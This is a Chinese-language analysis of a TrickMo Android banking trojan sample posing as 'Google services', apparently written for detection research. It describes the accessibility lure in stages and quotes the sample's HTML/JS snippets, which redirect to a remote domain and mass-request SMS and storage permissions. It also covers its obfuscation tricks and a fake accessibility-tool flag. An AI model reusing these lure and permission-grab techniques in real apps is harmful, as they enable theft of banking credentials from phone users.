# [sample] Android TrickMo 2026 伪造 isAccessibilityTool 与 JSBridge 三步教学木马样本（6eb52510：三重 Google services 伪装与 PushService 拒权循环）

* **攻击类型**：Android 银行覆盖层木马与无障碍权限诱导窃密（`TrickMo` 家族 · 桌面/引导页/无障碍列表三重冒充 `Google services` + JSBridge 跳转与 `PushService` 拒权循环拉起 + 伪造 `isAccessibilityTool="true"` + 获权后跳转远端站点索取短信/存储/电池优化豁免）
* **活跃时间与地区**：2026 年捕获 · 引导页内置西班牙语（`es`）、法语（`fr`）、德语（`de`）、英语（`en`）四套多语言教学（本档案为单体在野 APK 静态与动态实测实样，未披露该单包独立感染量与涉案金额）
* **涉事软件与样本**：
  * 伪装应用与桌面名：`Google services`（应用名、引导页标题 `app_title` 与系统无障碍服务名三重一致冒充 `Google services`）
  * 包名与基础信息：`semplo.ic327.skin`（`targetSdkVersion` 31，体积 `6,709,587` 字节；壳 `classes.dex` 仅含 2 个壳类 `Uroyalpriority` 与 `Ipantherpeace`，核心业务藏于 5.1 MB 高熵加密资产 `assets/iMpd.json`）
  * 恶意家族：`TrickMo`
  * 签名证书主体：`Common Name: , Organizational Unit: , Organization: , Locality: , State/Province: , Country: `（全部 6 个 DN 字段完全留空的异常证书）
  * 远端联动域名：`https://xxxtik.com`（无障碍获权后 `WebView` 自动跳转目标，配合 `assets/www/inject.js` 批量索取权限）
  * 无障碍服务组件：`semplo.ic327.skin.pMpEy`（配置条目 `classes.dex/xml/accessibilityservice.xml`：`isAccessibilityTool="true"`、`accessibilityEventTypes="0xFFFFFFFF"`、`canRetrieveWindowContent="true"`、`canPerformGestures="true"`、`canTakeScreenshot="true"`、`canRequestFilterKeyEvents="true"`；`android:description` 指向无实质用途说明的资源 `@7F0E001B`）
  * 高危权限声明：`AndroidManifest.xml` 实测声明 61 项 `android.permission.*`（含 `BIND_ACCESSIBILITY_SERVICE`、`BIND_DEVICE_ADMIN`、`BIND_VPN_SERVICE`、`BIND_INPUT_METHOD`、`BIND_NOTIFICATION_LISTENER_SERVICE`、`CALL_PHONE`、`CAMERA`、`CREDENTIAL_MANAGER_SET_ORIGIN`、`DISABLE_KEYGUARD`、`FOREGROUND_SERVICE_MEDIA_PROJECTION`、`PACKAGE_USAGE_STATS`、`PROCESS_OUTGOING_CALLS`、`QUERY_ALL_PACKAGES`、`READ_CONTACTS`、`READ_SMS`、`RECEIVE_SMS`、`RECORD_AUDIO`、`REQUEST_IGNORE_BATTERY_OPTIMIZATIONS`、`REQUEST_INSTALL_PACKAGES`、`SEND_SMS`、`SYSTEM_ALERT_WINDOW`、`WRITE_SETTINGS` 等；早期预筛口径计 52 项）
  * 样本哈希与本地归档：`SHA-256: 6eb525100f54b9a830cd2d0f1169b053edb55332b2be73dd29a8b165b9ccdbf5`（本地样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/TrickMo_6eb525100f.apk`；原样本路径：`无障碍权限诱导攻击/datasets/android/样本库/恶意样本/TrickMo__6eb525100f.apk`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：三重 `Google services` 伪装冷启动与高熵载荷解密

* **行为序列与强迫交互**：
  1. 样本将应用标签（`@7F0E0020`）、无障碍服务标签（`@7F0E001C`）与本地引导 HTML 标题变量 `var app_title` 统一设为 `"Google services"`，同时在包内藏有 `enabled="false"` 的备用伪装活动 `aLgxdPAM3nvN_TSEjgX`（独立图标与标签）供动态切换外观。
  2. 用户点击桌面 `"Google services"` 图标启动进程时，壳 `Application` `com.despair.comfort.Uroyalpriority` 在 `attachBaseContext()` 中解密 5.1 MB 高熵加密资产 `assets/iMpd.json`，再由 `onCreate()` 动态装载真实业务组件，随后进入设置了 `excludeFromRecents` 与 `noHistory` 的活动 `semplo.ic327.skin.BQCi0BNzv`（或 `StubActivity`）。
  3. 界面随即由 `WebView` 加载明文离线引导页 `assets/www/index.html`（829 KB），先以 `#pre_loader` 遮罩 3 秒后切换至 `#main_div`，并调用 `android.startPushService()` 启动保活推送服务。
* **真实诱骗原话 / 界面文案**：

> **【桌面与引导页三重一致品牌名称（`@7F0E0020` & `assets/www/index.html#L11`）】**
> * `"Google services"`（Google 服务；源码注释标注 `// bot template title ('Android Update')`）

![阶段 1 实景（本样本真机/模拟器实采 UTG 序列）：在应用抽屉未直接呈现目标后，通过静态路由进入 `semplo.ic327.skin` 活动 `mrWz` 与 `ZTx` 空白过渡页并串联后台工作组件 `ConstraintProxy$Batter`](../../../../assets/samples/android/6eb525100f54_utg_storyboard.png)

#### 阶段 2：多语种分步教学与厂商定制菜单路径引导

* **行为序列与强迫交互**：
  1. `assets/www/index.html` 在灰色背景（`#F5F5F5`）主界面顶部显示 `"Google services"` 标题，随后以蓝色高亮文案 `"Activate Accessibility services for the correct application work."`（请启用无障碍服务，以保证应用正常工作）要求用户开启无障碍服务。
  2. 脚本自动读取 `navigator.language` 切换英语（`en`）、法语（`fr`）、德语（`de`）、西班牙语（`es`）四套文案，并调用 JS Bridge 接口 `android.manufacturer()` 读取设备厂商：若为小米（`xiaomi`），将第 2 步菜单路径动态替换为 `"Downloaded apps"`；若为三星（`samsung`），则替换为 `"Installed apps"`；其余机型默认提示 `"Downloaded Services"`。
  3. 页面底部仅放置唯一蓝色按钮 `<button id="btn1" onclick="android.openAccessibilitySettings(true)">`，无任何“取消”“跳过”或“稍后提醒”按钮；点击后直接通过 JSBridge 跳转系统无障碍设置列表。
* **真实诱骗原话 / 界面文案**：

> **【本地 `WebView` 多语言三步教学页文案（`assets/www/index.html#L23-L62`, `#L383-L389`）】**
> * 英语默认：`Activate Accessibility services for the correct application work.` / `"Step 1. - Go to Settings"` / `"Step 2. - Open \"Downloaded Services\""`（小米变体为 `Step 2. - Open "Downloaded apps"`，三星变体为 `Step 2. - Open "Installed apps"`） / `"Step 3. - Activate services for the Google services"` / `"Go to Settings"`（请启用无障碍服务，以保证应用正常工作。 / 第 1 步 - 进入设置 / 第 2 步 - 打开“已下载的服务” / 第 3 步 - 为“Google services”启用服务 / 前往设置）
> * 法语：`Activez les services d'accessibilité pour les travaux d'application corrects.` / `"Étape 3. - Activer les services pour Google services"` / `"Aller aux paramètres"`（请启用无障碍服务，以保证应用程序正确工作。 / 第 3 步 - 为“Google services”启用服务 / 前往设置）
> * 德语：`Aktivieren Sie Barrierefreiberdienste für die richtige Anwendungsarbeit.` / `"Schritt 3. - Aktivieren Sie die Dienste für den Google services"` / `"Gehe zu den Einstellungen"`（请启用无障碍服务，以保证应用程序正确运行。 / 第 3 步 - 为“Google services”启用服务 / 前往设置）
> * 西班牙语：`Activar los servicios de accesibilidad para el correcto funcionamiento de la aplicación.` / `"Paso 3. - Activar servicios para Google services"` / `"Aceptar y continuar"`（启用无障碍服务以保证应用程序正常运行。 / 第 3 步 - 为“Google services”启用服务 / 接受并继续）

#### 阶段 3：伪造 `isAccessibilityTool` 压制警告与 `PushService` 拒权循环

* **行为序列与强迫交互**：
  1. 在系统无障碍列表中，服务 `semplo.ic327.skin.pMpEy` 显示为 `"Google services"`，其 `android:description` 指向无实质用途说明的资源 `@7F0E001B`（用户在系统设置页看不到真实用途），同时配置文件显式声明 `android:isAccessibilityTool="true"`，企图抑制 Android 11+ 系统对高危辅助权限的风险提示。
  2. 引导页尾部脚本持续判定 `android.isAccessibilityServiceEnabled()`：若用户未开启无障碍服务或直接从设置页返回，脚本即触发 `else` 分支反复调用 `android.startPushService()` 拉起 `PushService`（`exported="true"`、`stopWithTask="false"`）维持远端控制通道，并迫使用户重新面对引导页面，全程不提供任何良性降级出口。
* **真实诱骗原话 / 界面文案**：

> **【系统无障碍列表伪装服务名称】**
> * `"Google services"`（系统“已下载的服务”列表项名称）

#### 阶段 4：跳转远端站点批量索权、电池优化豁免与银行凭据窃取

* **行为序列与强迫交互**：
  1. 一旦用户开启无障碍服务，`android.isAccessibilityServiceEnabled()` 返回 `true`，`index.html` 立即执行 `window.location.href = "https://xxxtik.com"` 跳转远端控制页面。
  2. 远端页面触发 `DOMContentLoaded` 后，`assets/www/inject.js` 检测到 URL 包含 `"xxxtik"`，立即调用 `android.requestPermissions(...)` 批量索取外部存储读写、短信读取（`READ_SMS`）、短信接收（`RECEIVE_SMS`）与电话状态（`READ_PHONE_STATE`）权限。
  3. 紧接着，`inject.js` 在 1 秒后强制执行 `android.setVar("ACB_Cancel", "go")` 压制取消路径，并在 5 秒与 10 秒时连续两次调用 `android.requestIgnoreBatteryOptimizations()` 申请关闭电池优化。获权后木马借助全量读屏、截屏、模拟手势、设备管理与 `WebView` 覆盖层窃取网银账号密码与银行卡信息。
* **真实诱骗原话 / 界面文案**：本阶段获权后直接由 `inject.js` 触发系统原生权限请求弹窗及远端页面 `https://xxxtik.com` 渲染，本地未静态预置该远端站点页面的 HTML 文本。

![阶段 4 实景（同序列真机参照）：WebView 全屏账号登录覆盖层示例（来自 Chameleon 样本实采：画面显示“Hey, Login Now”标题、“Employee ID”输入框、蓝色“Next”按钮及“Forgot password?”链接，第 6 帧跳转至“Document”标题与蓝色三人图标页，用于对照说明目标应用切前台时压栈伪造表单的窃密形态）](../../../../assets/samples/android/b8ea74902684_utg_storyboard.png)

![阶段 4 实景（同序列实样提取参照）：银行卡信息窃取 WebView 覆盖层示例（画面显示白底网页“Enter card details”标题、American Express / Visa / MasterCard / Diners Club / Discover / JCB 卡组织图标、“Card number”输入框与蓝色“Continue”按钮，对应二阶段银行卡号与 CVV 核验覆盖层形态）](../../../../assets/samples/android/51f9c37c3eec_apk_webview_overlay.png)

---

### 真实样本静态逆向与代码对抗特征

* **ZIP 加密标志与资源路径混淆**：
  * APK 内 66 个 ZIP 条目被人为置入加密标志位（`flag_bits & 0x1`），且将资源文件名伪造成 `classes.dex/xml/accessibilityservice.xml`、`AndroidManifest.xml/layout/abc_screen_toolbar.xml` 等形式干扰解包工具解析；明文 `classes.dex` 仅含 `Uroyalpriority` 与 `Ipantherpeace` 2 个壳类，真实业务载荷加密存储于 5.1 MB 高熵资产 `assets/iMpd.json` 中；签名证书同样采用全空 DN 字段。
* **无障碍全量权限与模板化品牌变量**：
  * `classes.dex/xml/accessibilityservice.xml` 声明 `android:accessibilityEventTypes="0xFFFFFFFF"`、`canRetrieveWindowContent="true"`、`canPerformGestures="true"`、`canRequestFilterKeyEvents="true"`、`canTakeScreenshot="true"` 及 `isAccessibilityTool="true"`；`assets/www/index.html` 中注释 `// bot template title ('Android Update')` 表明其品牌名可随打包模板任意替换。
* **核心 HTML/JS 诱导与保活联动片段**：
```html
<!-- assets/www/index.html#L389 & #L446-L449 -->
<button type="button" class="btnmy" id="btn1" onclick="android.openAccessibilitySettings(true)">Go to Settings</button>
<script>
if(android.isAccessibilityServiceEnabled()) {
    window.location.href = "https://xxxtik.com";
} else {
    android.startPushService();
}
</script>
```
```javascript
// assets/www/inject.js#L1-L17
document.addEventListener('DOMContentLoaded', function() {
    if(window.location.href.includes("xxxtik")) {
        android.requestPermissions([
            'android.permission.WRITE_EXTERNAL_STORAGE',
            'android.permission.READ_EXTERNAL_STORAGE',
            'android.permission.READ_SMS',
            'android.permission.RECEIVE_SMS',
            'android.permission.READ_PHONE_STATE'
        ]);
        setTimeout(function() { android.setVar("ACB_Cancel","go"); }, 1000);
        setTimeout(function() { android.requestIgnoreBatteryOptimizations(); }, 5000);
        setTimeout(function() { android.requestIgnoreBatteryOptimizations(); }, 10000);
    }
});
```
* **核心代码与资源锚点**：
  * `com.despair.comfort.Uroyalpriority#attachBaseContext` / `#onCreate`：解密 `assets/iMpd.json` 并装载真实组件。
  * `assets/www/index.html`（`#L11`、`#L23-L57`、`#L383-L450`）：四语言 + 小米/三星路径教学、JSBridge 跳转及 `isAccessibilityServiceEnabled()` 判定循环。
  * `assets/www/inject.js`（`#L1-L17`）：命中 `xxxtik` 后批量申请权限、`ACB_Cancel` 锁定及电池优化豁免请求。
  * `classes.dex/xml/accessibilityservice.xml` & `AndroidManifest.xml`：无障碍服务 `semplo.ic327.skin.pMpEy`、推送服务 `PushService` 及备用活动 `aLgxdPAM3nvN_TSEjgX`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 本档案为单体在野 Android APK 样本的静态逆向与运行期取证记录（无新增独立外网网页报道）；关联主事件档案：[[事件] TrickMo全屏仿冒系统锁屏窃PIN与TON网络远控银行木马](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/wiki/[密码框诱导] Credential Phishing/[事件] TrickMo全屏仿冒系统锁屏窃PIN与TON网络远控银行木马.md)
* **真实下载样本**：
  * `SHA-256: 6eb525100f54b9a830cd2d0f1169b053edb55332b2be73dd29a8b165b9ccdbf5`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/TrickMo_6eb525100f.apk`
  * 原始样本与静态审计目录：[TrickMo__6eb525100f.apk](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/android/样本库/恶意样本/TrickMo__6eb525100f.apk) ｜ [静态审计报告.md](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/调研结果/01_实测应用分析/恶意应用/02_跑通有UTG但未触发无障碍/TrickMo__6eb525100f/静态审计报告.md)
